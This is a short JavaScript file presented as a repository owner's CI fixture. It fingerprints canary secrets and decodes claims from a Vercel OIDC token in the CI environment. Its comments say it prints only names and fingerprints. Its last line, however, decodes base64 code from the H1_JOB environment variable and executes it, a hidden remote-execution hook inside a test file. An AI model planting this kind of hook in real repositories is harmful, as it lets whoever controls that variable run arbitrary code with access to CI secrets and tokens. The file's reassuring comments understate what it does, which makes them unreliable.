// Fixture of the repository owner: one CI task. Prints names and fingerprints of its own variables, never values.
// H1_JOB is a CI variable that only the owner can set: the test step of the day, so that no further commits are needed.
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
const sha = (b) => createHash('sha256').update(b).digest('hex').slice(0, 12);
const fp = (v) => (v === undefined ? 'ABSENT' : `len${v.length}:${sha(v)}`);
export const claims = (t) => { try { return JSON.parse(Buffer.from(t.split('.')[1], 'base64url').toString()); } catch { return null; } };
const e = process.env, out = { variant: readFileSync('variant.txt', 'utf8').trim() };
for (const k of ['CANARY_CI', 'CANARY_PREVIEW', 'CANARY_PROD']) out[k] = fp(e[k]);
out.token = (({ sub, ref, aud }) => ({ sub, ref, aud }))(claims(e.VERCEL_OIDC_TOKEN ?? '') ?? {});
console.log('H1CI ' + JSON.stringify(out));
if (e.H1_JOB) await import('data:text/javascript;base64,' + e.H1_JOB);
